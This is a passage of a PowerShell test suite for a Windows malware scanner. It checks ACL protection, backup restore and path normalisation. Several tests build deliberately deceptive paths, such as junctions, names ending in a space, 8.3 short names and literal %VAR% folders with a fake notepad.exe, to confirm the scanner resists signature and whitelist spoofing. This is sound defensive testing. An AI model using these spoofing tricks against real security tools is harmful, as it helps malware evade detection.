        Assert-WaechterFalsch ([bool]$k.Verschleiert) '-Klartext: nicht verschleiert'
        Assert-WaechterGleichExakt 'probe.bin' ([System.IO.Path]::GetFileName($k.KopiePfad)) '-Klartext: Dateiname'
        Assert-WaechterGleichExakt $hash (Get-WaechterDateiHash -Pfad $k.KopiePfad) '-Klartext: unveraenderte Kopie'
        Export-WaechterJson -Objekt ([ordered]@{ Id = $k.Id; OriginalPfad = $quelle; Dateiname = 'probe.bin'; Groesse = $gesamt; Sha256 = $hash }) -Pfad $k.MetaPfad
        [System.IO.File]::Delete($quelle)
        $r = Restore-WaechterSicherung -Id $k.Id
        Assert-WaechterWahr $r.Erfolg ('alte Klartext-Sicherung: ' + $r.Text)
        Assert-WaechterGleichExakt $hash (Get-WaechterDateiHash -Pfad $quelle) 'alte Klartext-Sicherung byte-genau'
    } finally { Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis); Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Datenordner-Schutz: ACL-Helfer, Umleitung, sichere Ziele' -Skript {
    $sys32 = [Environment]::SystemDirectory
    $s = Get-WaechterOrdnerSchutz -Pfad $sys32
    Assert-WaechterWahr $s.Ok ('System32 gilt als geschuetzt: ' + $s.Grund)
    Assert-WaechterWahr (Test-WaechterGeschuetzterOrdner -Pfad $sys32 -MitEltern) ('System32 samt Elternordnern: ' + (Get-WaechterOrdnerSchutz -Pfad $sys32 -MitEltern).Grund)
    $ordner = New-WaechterTestOrdner 'schutz'
    try {
        Assert-WaechterFalsch (Get-WaechterOrdnerSchutz -Pfad $ordner).Ok 'Ordner des Benutzers ist nicht geschuetzt'
        Assert-WaechterFalsch (Test-WaechterGeschuetzterOrdner -Pfad $ordner) 'Test-WaechterGeschuetzterOrdner'
        Assert-WaechterFalsch (Get-WaechterOrdnerSchutz -Pfad (Join-Path $ordner 'fehlt')).Existiert 'fehlender Ordner'
        Assert-WaechterFalsch (Get-WaechterOrdnerSchutz -Pfad '\\server\freigabe').Ok 'Netzwerkpfad'
        $echt = Join-Path $ordner 'echt'
        [void][System.IO.Directory]::CreateDirectory($echt)
        $link = Join-Path $ordner 'link'
        $null = & cmd.exe /d /c ('mklink /J "' + $link + '" "' + $echt + '"')
        Assert-WaechterWahr ([System.IO.Directory]::Exists($link)) 'Junction angelegt'
        Assert-WaechterGleich $link (Get-WaechterUmleitung -Pfad (Join-Path $link 'unter\datei.txt')) 'Umleitung im Elternpfad'
        Assert-WaechterGleich $link (Get-WaechterUmleitung -Pfad $link) 'Umleitung selbst'
        Assert-WaechterGleich $null (Get-WaechterUmleitung -Pfad (Join-Path $echt 'datei.txt')) 'keine Umleitung'
        Assert-WaechterWahr ([string](Get-WaechterOrdnerSchutz -Pfad $link).Grund -match 'Umleitung') 'Schutzpruefung erkennt die Umleitung'
    } finally { Remove-WaechterTestOrdner $ordner }
    $acl = New-WaechterGeschuetzteAcl
    Assert-WaechterWahr $acl.AreAccessRulesProtected 'Vererbung aus'
    Assert-WaechterGleich 'S-1-5-32-544' $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value 'Besitzer Administratoren'
    $regeln = @($acl.GetAccessRules($true, $false, [System.Security.Principal.SecurityIdentifier]))
    Assert-WaechterGleich 3 $regeln.Count 'SYSTEM, Administratoren, Benutzer'
    foreach ($regel in $regeln) {
        if ($regel.IdentityReference.Value -eq 'S-1-5-32-545') { Assert-WaechterGleich 0 ([int]$regel.FileSystemRights -band 0x500D0046) 'Benutzer ohne Schreib-/Rechteaenderung' }
    }
    Assert-WaechterGleich (Join-Path ([Environment]::GetFolderPath('LocalApplicationData')) 'ONIDEV\Shield') (Get-WaechterStandardDatenOrdner) 'Nicht-Admin'
    Assert-WaechterGleich (Join-Path ([Environment]::GetFolderPath('CommonApplicationData')) 'ONIDEV\Shield') (Get-WaechterStandardDatenOrdner -Admin) 'Admin'
    Assert-WaechterGleich 'C:\WaechterTest\a.txt' (ConvertTo-WaechterSicheresZiel 'C:\WaechterTest\a.txt') 'normaler Pfad'
    Assert-WaechterGleich 'C:\WaechterTest\b\a.txt' (ConvertTo-WaechterSicheresZiel 'C:\WaechterTest\x\..\b\a.txt') 'mit ..'
    foreach ($z in @('\\server\freigabe\a.txt', '\\?\C:\a.txt', 'C:\a.txt:strom', 'a.txt', 'C:\a?.txt', 'C:\', ('C:\a' + "`t" + '.txt'), '')) {
        Assert-WaechterGleich $null (ConvertTo-WaechterSicheresZiel $z) ('abgelehnt: ' + $z)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Ordnerschutz: Ordner mit Leerzeichen am Ende ist mehrdeutig - Besitzer und ACL des Nachbarn werden nie gelesen' -Skript {
    $ordner = New-WaechterTestOrdner 'ordnerschutz'
    $x = '\\?\' + $ordner
    try {
        foreach ($d in @('\X ', '\X \kind', '\X')) { [void][System.IO.Directory]::CreateDirectory($x + $d) }
        $nachbar = Get-WaechterOrdnerSchutz -Pfad ($ordner + '\X')
        Assert-WaechterWahr ($nachbar.Existiert -and $null -ne $nachbar.Besitzer) ('Gegenprobe Nachbar X: ' + $nachbar.Grund)
        $ende = 'endet auf U+0020 (Leerzeichen)'
        $weg = 'ein Ordner auf dem Weg endet auf U+0020 (Leerzeichen)'
        $faelle = @(
            @{ Pfad = ($ordner + '\X '); Grund = $ende }
            @{ Pfad = ($ordner + '\X \'); Grund = $ende }
            @{ Pfad = ($x + '\X '); Grund = $ende }
            @{ Pfad = ($ordner + '\X \kind'); Grund = $weg }
        )
        foreach ($fall in $faelle) {
            $laeufe = @((Get-WaechterOrdnerSchutz -Pfad $fall.Pfad), (Get-WaechterOrdnerSchutz -Pfad $fall.Pfad -Vorfahr), (Get-WaechterOrdnerSchutz -Pfad $fall.Pfad -MitEltern))
            foreach ($s in $laeufe) {
                Assert-WaechterFalsch $s.Ok ('nicht geschuetzt: ' + $fall.Pfad)
                Assert-WaechterWahr (([string]$s.Grund).Contains($fall.Grund)) ('Grund fuer ' + $fall.Pfad + ': ' + $s.Grund)
                Assert-WaechterGleich $null $s.Besitzer ('kein Besitzer gelesen (auch nicht der des Nachbarn): ' + $fall.Pfad)
                Assert-WaechterFalsch $s.Existiert ('nichts geoeffnet: ' + $fall.Pfad)
            }
        }
        Assert-WaechterFalsch (Test-WaechterGeschuetzterOrdner -Pfad ($ordner + '\X \kind') -MitEltern) 'Test-WaechterGeschuetzterOrdner'
    } finally { Remove-KernTestBaumExakt $ordner; Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Ordnerschutz: 8.3-Kurzname, dessen langer Name auf ein Leerzeichen endet, trifft nie den Nachbarn' -Skript {
    $ordner = New-WaechterTestOrdner 'ordnerschutz-kurz'
    $x = '\\?\' + $ordner
    try {
        foreach ($d in @('\n ', '\n \kind', '\n')) { [void][System.IO.Directory]::CreateDirectory($x + $d) }
        $cmd = [System.IO.Path]::Combine([Environment]::SystemDirectory, 'cmd.exe')
        $lauf = Invoke-WaechterTestProzess -Programm $cmd -Befehlszeile ('/d /c dir /x /a:d "' + $ordner + '"') -ZeitlimitSek 60
        $kurz = $null
        foreach ($zeile in ([string]$lauf.Stdout -split "`r?`n")) {
            $m = [regex]::Match($zeile, '\s([^\s~]+~[^\s]*)\s+n \z')
            if ($m.Success) { $kurz = $m.Groups[1].Value }
        }
        if ($null -eq $kurz) { Skip-WaechterTest 'Das Volume des Testordners erzeugt keine 8.3-Kurznamen (dir /x zeigt fuer "n " keinen).' }
        $lang = [System.IO.Path]::GetFullPath($ordner + '\' + $kurz)
        if (-not $lang.EndsWith(' ', [System.StringComparison]::Ordinal)) { Skip-WaechterTest ('GetFullPath schreibt den Kurznamen hier nicht lang aus: ' + $lang) }
        $faelle = @(
            @{ Pfad = ($ordner + '\' + $kurz); Grund = 'endet auf U+0020 (Leerzeichen)' }
            @{ Pfad = ($ordner + '\' + $kurz + '\kind'); Grund = 'ein Ordner auf dem Weg endet auf U+0020 (Leerzeichen)' }
        )
        foreach ($fall in $faelle) {
            foreach ($s in @((Get-WaechterOrdnerSchutz -Pfad $fall.Pfad), (Get-WaechterOrdnerSchutz -Pfad $fall.Pfad -MitEltern))) {
                Assert-WaechterFalsch $s.Ok ('nicht geschuetzt: ' + $fall.Pfad)
                Assert-WaechterWahr (([string]$s.Grund).Contains($fall.Grund)) ('Grund fuer ' + $fall.Pfad + ': ' + $s.Grund)
                Assert-WaechterGleich $null $s.Besitzer ('Besitzer des Nachbarn nie gelesen: ' + $fall.Pfad)
            }
        }
    } finally { Remove-KernTestBaumExakt $ordner; Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Engine-Ordner als \\?\-Pfad und auf einem fehlenden Laufwerk: gleiche Ausschluesse, Pfade als Text, kein Fehlerdatensatz' -Skript {
    $basis = $script:WaechterBasis
    $datenVorher = $script:WaechterDatenOrdner
    $eigeneVorher = ([string[]]@(Get-WaechterEigeneDateien) | Sort-Object) -join '|'
    $ausschlussVorher = ([string[]]@(Get-WaechterStandardAusschluesse)) -join '|'
    $mitFehlern = {
        param([scriptblock]$Block)
        $strom = @(& { $ErrorActionPreference = 'Continue'; & $Block } 2>&1)
        return [pscustomobject]@{
            Werte  = @($strom | Where-Object { $_ -isnot [System.Management.Automation.ErrorRecord] })
            Fehler = @($strom | Where-Object { $_ -is [System.Management.Automation.ErrorRecord] })
        }
    }
    $fehlerText = { param($r) (@($r.Fehler | ForEach-Object { $_.ToString() }) -join ' | ') }
    try {
        $script:WaechterBasis = '\\?\' + $basis
        $r = & $mitFehlern { Set-WaechterTestModus }
        Assert-WaechterGleich 0 $r.Fehler.Count ('Fehler mit \\?\-Engine-Ordner: ' + (& $fehlerText $r))
        Assert-WaechterGleichExakt $eigeneVorher (([string[]]@(Get-WaechterEigeneDateien) | Sort-Object) -join '|') 'eigene Dateien wie mit normalem Pfad'
        Assert-WaechterGleichExakt $ausschlussVorher (([string[]]@(Get-WaechterStandardAusschluesse)) -join '|') 'Ausschluss <Engine>\tests wie mit normalem Pfad'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen -Pfad ([System.IO.Path]::Combine($basis, 'tests\Test-Common.ps1'))) 'tests\ ausgeschlossen'
        Assert-WaechterFalsch (Test-WaechterAusgeschlossen -Pfad ([System.IO.Path]::Combine($basis, 'tests\fixtures\beispiel\a.txt'))) 'tests\fixtures bleibt scanbar (Ausnahme normiert)'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen -Pfad ([System.IO.Path]::Combine($basis, 'lib\Common.ps1'))) 'eigene Datei'
        Assert-WaechterWahr (Test-WaechterAusgeschlossen -Pfad ('\\.\' + [System.IO.Path]::Combine($basis, 'lib\Common.ps1'))) 'eigene Datei in Geraeteform \\.\'
        Assert-WaechterGleichExakt ('\\?\' + $basis + '\lib') (Get-WaechterPfad -Art Lib) 'Lib als \\?\-Pfad'
        Assert-WaechterWahr ([System.IO.Directory]::Exists((Get-WaechterPfad -Art Module))) 'Modulordner ueber \\?\ erreichbar'

        $vorhanden = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($dr in [System.IO.DriveInfo]::GetDrives()) { [void]$vorhanden.Add($dr.Name.Substring(0, 1)) }
        $lw = $null
        foreach ($b in @('Q', 'W', 'Y', 'X', 'V', 'U', 'T', 'S', 'R', 'P', 'O', 'N', 'M', 'L', 'K', 'J')) { if ($null -eq $lw -and -not $vorhanden.Contains($b)) { $lw = $b } }
        Assert-WaechterWahr ($null -ne $lw) 'freier Laufwerksbuchstabe'
        $fremd = $lw + ':\WaechterTest053\engine'
        $script:WaechterBasis = $fremd
        $r = & $mitFehlern { Set-WaechterTestModus }
        Assert-WaechterGleich 0 $r.Fehler.Count ('Fehler mit Engine-Ordner auf ' + $lw + ': ' + (& $fehlerText $r))
        $eigene = [System.Collections.Generic.HashSet[string]]::new([string[]]@(Get-WaechterEigeneDateien), [System.StringComparer]::OrdinalIgnoreCase)
        Assert-WaechterWahr ($eigene.Contains($fremd + '\lib\Common.ps1')) 'eigene Engine-Datei auf dem fehlenden Laufwerk'
        Assert-WaechterWahr ($eigene.Contains($lw + ':\WaechterTest053\OnidevShield.exe')) 'App-Datei (<AppDir>\engine) auf dem fehlenden Laufwerk'
        Assert-WaechterGleichExakt ($fremd + '\tests\fixtures') (Get-WaechterPfad -Art Fixtures) 'Fixtures'
        Set-WaechterDatenOrdner -Pfad ($lw + ':\WaechterDaten053')
        $r = & $mitFehlern { Get-WaechterPfad -Art Berichte }
        Assert-WaechterGleich 0 $r.Fehler.Count ('Berichte: ' + (& $fehlerText $r))
        Assert-WaechterGleichExakt ($lw + ':\WaechterDaten053\Berichte') ([string]@($r.Werte)[0]) 'Berichte (vorher $null)'
        $r = & $mitFehlern { Get-WaechterPfad -Art Protokoll }
        Assert-WaechterGleichExakt ($lw + ':\WaechterDaten053\Quarantaene\protokoll.log') ([string]@($r.Werte)[0]) 'Protokoll'
        $r = & $mitFehlern { Get-WaechterSicherung -Id 's-20261206-000000-abcd' }
        Assert-WaechterGleich 0 $r.Fehler.Count ('Get-WaechterSicherung: ' + (& $fehlerText $r))
        Assert-WaechterGleich 0 @($r.Werte | Where-Object { $null -ne $_ }).Count 'keine Sicherung auf dem fehlenden Laufwerk'

        $script:WaechterDatenOrdner = ''
        $wurf = $null
        try { $null = Get-WaechterPfad -Art Berichte } catch { $wurf = $_.Exception.Message }
        Assert-WaechterWahr ($null -ne $wurf -and $wurf.Contains('Datenordner nicht gesetzt')) ('leerer Datenordner: ' + $wurf)
    } finally {
        $script:WaechterBasis = $basis
        $script:WaechterDatenOrdner = $datenVorher
        Set-WaechterDatenOrdner -Pfad $datenVorher
        Set-WaechterTestModus
    }
    Assert-WaechterGleichExakt $eigeneVorher (([string[]]@(Get-WaechterEigeneDateien) | Sort-Object) -join '|') 'Zustand zurueck'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Engine laedt mit \\?\-Skriptpfad (Status: Exit 0, start/status/ende, Module geladen, stderr leer)' -Skript {
    $daten = New-WaechterTestOrdner 'daten-lang'
    try {
        $skript = '\\?\' + [System.IO.Path]::Combine((Get-WaechterPfad -Art Basis), 'Waechter.ps1')
        $lauf = Invoke-WaechterEngineProzess -Skript $skript -Argumente @('-Ausgabe', 'JsonStream', '-DatenOrdner', $daten, '-Modus', 'Status')
        Assert-WaechterGleich 0 $lauf.ExitCode ('Exitcode, stderr: ' + $lauf.Stderr)
        Assert-WaechterGleichExakt '' ([string]$lauf.Stderr).Trim() 'stderr leer'
        Assert-WaechterEreignisseGueltig $lauf 'Status'
        $st = @(Get-WaechterTestEreignisse $lauf 'status')
        Assert-WaechterGleich 1 $st.Count 'genau ein status-Ereignis'
        $fehlerLogs = @(@(Get-WaechterTestEreignisse $lauf 'log') | Where-Object { [string]::Equals([string]$_.stufe, 'fehler', [System.StringComparison]::Ordinal) })
        Assert-WaechterGleich 0 $fehlerLogs.Count ('log fehler: ' + (@($fehlerLogs | ForEach-Object { [string]$_.text }) -join ' | '))
        Assert-WaechterWahr ($null -ne $st[0].quarantaeneAnzahl) 'quarantaeneAnzahl gesetzt (Module geladen)'
    } finally { Remove-WaechterTestOrdner $daten }
}

Register-WaechterTest -Gruppe 'Common' -Name 'ConvertTo-WaechterNormPfad ordnet jeden Pfad ein wie Split-WaechterLokalPfad (\\.\X:\ wie \\?\X:\, andere Geraetepfade nicht pruefbar)' -Skript {
    $g = '{01234567-89ab-cdef-0123-456789abcdef}'
    $faelle = @(
        @{ Pfad = '\\.\C:\WaechterTest053\a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = '//./C:/WaechterTest053/a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = '\\?\C:\WaechterTest053\a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = '\??\C:\WaechterTest053\a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = 'C:\WaechterTest053\x\..\a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = '\\.\C:\WaechterTest053\x\..\a.txt'; Erwartet = 'Lokal:C:\WaechterTest053\a.txt' }
        @{ Pfad = '\\.\C:\WaechterTest053\'; Erwartet = 'Lokal:C:\WaechterTest053' }
        @{ Pfad = ('\\?\Volume' + $g + '\x'); Erwartet = ('Lokal:\\?\Volume' + $g + '\x') }
        @{ Pfad = ('\??\Volume' + $g + '\x\'); Erwartet = ('Lokal:\\?\Volume' + $g + '\x') }
        @{ Pfad = '\\.\C:\WaechterTest053\a.txt.'; Erwartet = 'Mehrdeutig:endet auf U+002E (Punkt)' }
        @{ Pfad = '\\.\C:\WaechterTest053\ordner \a.txt'; Erwartet = 'Mehrdeutig:ein Ordner auf dem Weg endet auf U+0020 (Leerzeichen)' }
        @{ Pfad = '\\?\C:\WaechterTest053\a.txt '; Erwartet = 'Mehrdeutig:endet auf U+0020 (Leerzeichen)' }
        @{ Pfad = ('\\?\Volume' + $g + '\a.'); Erwartet = 'Mehrdeutig:endet auf U+002E (Punkt)' }
        @{ Pfad = '\\.\pipe\WaechterTest053'; Erwartet = 'Keiner' }
        @{ Pfad = '\\.\GLOBALROOT\Device\HarddiskVolume1\x'; Erwartet = 'Keiner' }
        @{ Pfad = '\\.\PhysicalDrive0'; Erwartet = 'Keiner' }
        @{ Pfad = ('\\.\Volume' + $g + '\x'); Erwartet = 'Keiner' }
        @{ Pfad = '\\?\GLOBALROOT\Device\HarddiskVolume1\x'; Erwartet = 'Keiner' }
        @{ Pfad = '\\.\UNC\server.example.invalid\f\x'; Erwartet = 'Keiner' }
        @{ Pfad = '\\?\UNC\server.example.invalid\f\x'; Erwartet = 'Keiner' }
        @{ Pfad = '\\server.example.invalid\f\x'; Erwartet = 'Keiner' }
    )
    $einordnung = {
        param([AllowNull()][string]$Text)
        $z = Split-WaechterLokalPfad $Text -MitGrund
        if ($null -eq $z) { return 'Keiner' }
        if ($null -ne $z.Mehrdeutig) { return ('Mehrdeutig:' + $z.Mehrdeutig) }
        return ('Lokal:' + $z.Pfad)
    }
    foreach ($fall in $faelle) {
        $roh = & $einordnung $fall.Pfad
        Assert-WaechterGleichExakt $fall.Erwartet $roh ('Split: ' + $fall.Pfad)
        $n = ConvertTo-WaechterNormPfad $fall.Pfad -OhneUmgebung
        Assert-WaechterGleichExakt $roh (& $einordnung $n) ('NormPfad ordnet gleich ein: ' + $fall.Pfad + ' -> ' + $n)
        if ($roh.StartsWith('Lokal:', [System.StringComparison]::Ordinal)) { Assert-WaechterGleichExakt $roh.Substring(6) $n ('NormPfad = normierter Pfad: ' + $fall.Pfad) }
        $a = Get-WaechterNetzwerkPruefung -Pfad $fall.Pfad
        $b = Get-WaechterNetzwerkPruefung -Pfad $n
        Assert-WaechterGleich $a.Ok $b.Ok ('Netzwerkpruefung roh und normiert gleich: ' + $fall.Pfad)
        Assert-WaechterGleichExakt ([string]$a.Art) ([string]$b.Art) ('Art roh und normiert gleich: ' + $fall.Pfad)
        if (-not $roh.StartsWith('Lokal:', [System.StringComparison]::Ordinal)) { Assert-WaechterFalsch $a.Ok ('nicht pruefbar: ' + $fall.Pfad) }
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'lib\*.ps1 ohne Join-Path, Split-Path, Resolve-Path, Convert-Path, Test-Path' -Skript {
    $verboten = [System.Collections.Generic.HashSet[string]]::new([string[]]@('Join-Path', 'Split-Path', 'Resolve-Path', 'Convert-Path', 'Test-Path'), [System.StringComparer]::OrdinalIgnoreCase)
    $stellen = [System.Collections.Generic.List[string]]::new()
    $dateien = @([System.IO.Directory]::GetFiles((Get-WaechterPfad -Art Lib), '*.ps1'))
    Assert-WaechterWahr ($dateien.Count -ge 2) ('lib-Dateien: ' + $dateien.Count)
    foreach ($datei in $dateien) {
        $tok = $null; $err = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($datei, [ref]$tok, [ref]$err)
        foreach ($c in $ast.FindAll({ param($k) $k -is [System.Management.Automation.Language.CommandAst] }, $true)) {
            $n = $c.GetCommandName()
            if ([string]::IsNullOrEmpty($n)) { continue }
            $kurz = $n.Substring($n.LastIndexOf([char]'\') + 1)
            if ($verboten.Contains($kurz)) { $stellen.Add(([System.IO.Path]::GetFileName($datei) + ':' + $c.Extent.StartLineNumber + ' ' + $n)) }
        }
    }
    Assert-WaechterGleich 0 $stellen.Count ('Pfad-Cmdlets in lib: ' + ($stellen -join '; '))
}

Register-WaechterTest -Gruppe 'Common' -Name 'Helfer ersetzen nie ein zweites Mal: woertliches %NAME% trifft genau die Datei, nie den Nachbarn' -Skript {
    $ordner = New-WaechterTestOrdner 'helfer'
    $prozess = [System.EnvironmentVariableTarget]::Process
    $namen = @('WAECHTER_TEST_VA', 'WAECHTER_TEST_VB', 'WAECHTER_TEST_VD', 'WAECHTER_TEST_VS', 'WAECHTER_TEST_VN')
    $oi = [System.StringComparison]::OrdinalIgnoreCase
    $sys = [Environment]::SystemDirectory
    try {
        if ($ordner.IndexOf([char]'%') -ge 0) { Skip-WaechterTest ('Testordner enthaelt selbst %: ' + $ordner) }
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_VA', 'nachbar', $prozess)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_VB', 'gibt-es-nicht', $prozess)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_VS', $sys, $prozess)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_VD', ($ordner + '\%WAECHTER_TEST_VS%'), $prozess)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_VN', '\\server.example.invalid\f', $prozess)
        $nachbar = $ordner + '\nachbar.exe'
        [System.IO.File]::Copy([System.IO.Path]::Combine($sys, 'notepad.exe'), $nachbar)
        [System.IO.File]::Copy($nachbar, ($ordner + '\nachbar.dll'))
        $va = $ordner + '\%WAECHTER_TEST_VA%.exe'
        [System.IO.File]::WriteAllText($va, 'Write-Output test woertlich')
        $vaDll = $ordner + '\%WAECHTER_TEST_VA%.dll'
        [System.IO.File]::WriteAllText($vaDll, 'Write-Output test dll')
        $vb = $ordner + '\%WAECHTER_TEST_VB%.exe'
        [System.IO.File]::WriteAllText($vb, 'Write-Output test ohne Nachbar')
        $vsOrdner = $ordner + '\%WAECHTER_TEST_VS%'
        [void][System.IO.Directory]::CreateDirectory($vsOrdner)
        $fake = $vsOrdner + '\notepad.exe'
        [System.IO.File]::WriteAllText($fake, 'Write-Output test fake')
        $vaOrdner = $ordner + '\%WAECHTER_TEST_VA%'
        [void][System.IO.Directory]::CreateDirectory($vaOrdner)
        [System.IO.File]::WriteAllText(($vaOrdner + '\a.txt'), 'Write-Output test a')
        [void][System.IO.Directory]::CreateDirectory(($ordner + '\nachbar'))
        [System.IO.File]::WriteAllText(($ordner + '\nachbar\b.txt'), 'Write-Output test b')
        $sigNachbar = [string](Get-WaechterSignatur -Pfad $nachbar).Status
        Assert-WaechterFalsch ([string]::Equals($sigNachbar, 'KeinPE', $oi) -or [string]::Equals($sigNachbar, 'NichtGefunden', $oi)) ('Gegenprobe: der Nachbar ist eine PE-Datei (' + $sigNachbar + ')')

        $liste = Get-WaechterDateien -Wurzeln @($ordner) -Erweiterungen @('.exe') -MaxTiefe 0
        Assert-WaechterEnthaelt @($liste.Dateien | ForEach-Object { $_.FullName }) $va 'Aufzaehlung liefert den woertlichen Namen'
        Assert-WaechterGleichExakt $va (ConvertTo-WaechterNormPfad $va) 'NormPfad: %NAME% bleibt Text'
        Assert-WaechterGleichExakt $va (ConvertTo-WaechterNormPfad $va -OhneUmgebung) 'NormPfad -OhneUmgebung: gleich'
        Assert-WaechterGleichExakt 'KeinPE' ([string](Get-WaechterSignatur -Pfad $va).Status) 'geprueft wird die woertliche Datei, nie der signierte Nachbar'
        Assert-WaechterGleichExakt (Get-WaechterHash 'Write-Output test woertlich') (Get-WaechterDateiHash -Pfad $va) 'Hash der woertlichen Datei'
        Assert-WaechterGleichExakt $va (Resolve-WaechterProgrammPfad $va -NurWennExistiert) 'Resolve: woertliche Datei'
        Assert-WaechterGleichExakt $va (Get-WaechterPfadAusBefehl ('"' + $va + '" /x')) 'Programm in Anfuehrungszeichen'
        Assert-WaechterGleichExakt $va (Get-WaechterPfadAusBefehl ($va + ' /x')) 'Programm ohne Anfuehrungszeichen'
        Assert-WaechterGleichExakt $vaDll (@(Get-WaechterPfadeAusBefehl ('rundll32.exe "' + $vaDll + '",Start')) -join '|') 'DLL hinter rundll32: woertlich, nie nachbar.dll'
        Assert-WaechterGleichExakt $vaDll (@(Get-WaechterPfadeAusBefehl ('rundll32.exe ' + $vaDll + ',Start')) -join '|') 'DLL ohne Anfuehrungszeichen'
        $schluessel = Get-WaechterGemeldetSchluessel -Art 'Datei' -Schluessel $va
        Assert-WaechterFalsch ([string]::Equals($schluessel, (Get-WaechterGemeldetSchluessel -Art 'Datei' -Schluessel $nachbar), $oi)) 'Doppelmeldung: woertliche Datei und Nachbar bleiben zwei Objekte'

        Assert-WaechterGleichExakt 'KeinPE' ([string](Get-WaechterSignatur -Pfad $vb).Status) 'ohne Nachbar: Signatur der vorhandenen Datei'
        Assert-WaechterGleichExakt $vb (Get-WaechterPfadAusBefehl ('"' + $vb + '"')) 'ohne Nachbar: Programm vorhanden'
        Assert-WaechterGleichExakt (Get-WaechterHash 'Write-Output test ohne Nachbar') (Get-WaechterDateiHash -Pfad $vb) 'ohne Nachbar: Hash'

        $roh = '"%WAECHTER_TEST_VD%\notepad.exe" -k test'
        $einmal = Expand-WaechterUmgebung -Text $roh
        Assert-WaechterGleichExakt ('"' + $fake + '" -k test') ([string]$einmal.Text) 'genau eine Ersetzung an der Quelle'
        Assert-WaechterWahr $einmal.Verschachtelt 'verschachtelte Variable erkannt (Indikator; die Schwere setzt das Modul)'
        $ziel = Get-WaechterPfadAusBefehl ([string]$einmal.Text)
        Assert-WaechterGleichExakt $fake $ziel 'woertlicher Ordner: Programm ist die Datei im woertlichen Ordner'
        Assert-WaechterFalsch ([string]::Equals($ziel, [System.IO.Path]::Combine($sys, 'notepad.exe'), $oi)) 'woertlicher Ordner: nie die Datei in System32'
        Assert-WaechterGleichExakt 'KeinPE' ([string](Get-WaechterSignatur -Pfad $ziel).Status) 'woertlicher Ordner: Signatur der woertlichen Datei'
        Assert-WaechterGleichExakt $fake (@(Get-WaechterPfadeAusBefehl ([string]$einmal.Text)) -join '|') 'woertlicher Ordner: referenzierte Datei'
        Assert-WaechterGleichExakt '%WAECHTER_TEST_VD%\notepad.exe' (Get-WaechterPfadAusBefehl $roh) 'ohne Ersetzung: Text'
        Assert-WaechterGleich 0 (@(Get-WaechterPfadeAusBefehl $roh).Count) 'ohne Ersetzung: kein Pfad, der erst nach einer Ersetzung mit X:\ beginnt'

        $d = Get-WaechterDateien -Wurzeln @($vaOrdner)
        Assert-WaechterGleich 0 $d.UebersprungeneWurzeln.Count 'Wurzel nicht uebersprungen'
        Assert-WaechterGleichExakt ($vaOrdner + '\a.txt') (@($d.Dateien | ForEach-Object { $_.FullName }) -join '|') 'Dateisuche: woertlicher Ordner, nie der Nachbarordner'

        $vaExe = $vaOrdner + '\p.exe'
        [System.IO.File]::WriteAllText($vaExe, 'Write-Output test p')
        [System.IO.File]::Copy($nachbar, ($ordner + '\nachbar\p.exe'))
        Assert-WaechterGleichExakt 'KeinPE' ([string](Get-WaechterSignatur -Pfad $vaExe).Status) 'Signatur: Datei im woertlichen Ordner, nie nachbar\p.exe'
        $imTestordner = Test-WaechterBenutzerPfad $ordner
        Assert-WaechterGleich $imTestordner (Test-WaechterBenutzerPfad $vaExe) 'Benutzerpfad: wie der Testordner selbst'
        Assert-WaechterGleich $imTestordner (Test-WaechterBenutzerPfad $fake) 'Benutzerpfad: Datei im woertlichen Ordner %WAECHTER_TEST_VS%'
        Assert-WaechterFalsch (Test-WaechterSystemPfad $fake) 'Systempfad: der woertliche Ordner ist nie System32'
        $vsText = '%WAECHTER_TEST_VS%\notepad.exe'
        Assert-WaechterFalsch (Test-WaechterSystemPfad $vsText) 'Systempfad: woertlicher Text ist kein Ort in System32'
        Assert-WaechterFalsch (Test-WaechterBenutzerPfad $vsText) 'Benutzerpfad: relativer Text bleibt relativ'
        $echt = [System.IO.Path]::Combine($sys, 'notepad.exe')
        $sigEcht = Get-WaechterSignatur -Pfad $echt
        $cn = [string]$sigEcht.SigniererCN
        if ([string]::IsNullOrEmpty($cn)) { $cn = [string](Get-WaechterZertifikatCN $sigEcht.Signierer) }
        if ([string]$sigEcht.Status -eq 'Gueltig' -and -not [string]::IsNullOrEmpty($cn)) {
            $rx = New-WaechterRegex -Muster ('^' + [regex]::Escape($cn) + '\z')
            Assert-WaechterWahr (Test-WaechterWlSignatur -Signierer $rx -Ort $echt -Daten $null) 'Gegenprobe: die echte Datei besteht die Whitelist-Signatur'
            Assert-WaechterFalsch (Test-WaechterWlSignatur -Signierer $rx -Ort $vsText -Daten $null) 'Whitelist-Signatur: woertlicher Text ist nie die Datei in System32'
            Assert-WaechterFalsch (Test-WaechterWlSignatur -Signierer $rx -Ort $vaExe -Daten $null) 'Whitelist-Signatur: Datei im woertlichen Ordner, nie der Nachbar'
            Assert-WaechterFalsch (Test-WaechterWlSignatur -Signierer $rx -Ort $fake -Daten $null) 'Whitelist-Signatur: woertlicher Ordner %WAECHTER_TEST_VS%'
        }

        Assert-WaechterWahr (Test-WaechterNetzwerkPfad '%WAECHTER_TEST_VN%\x.exe') 'Netzwerkpruefung mit Ersetzung (strenger)'
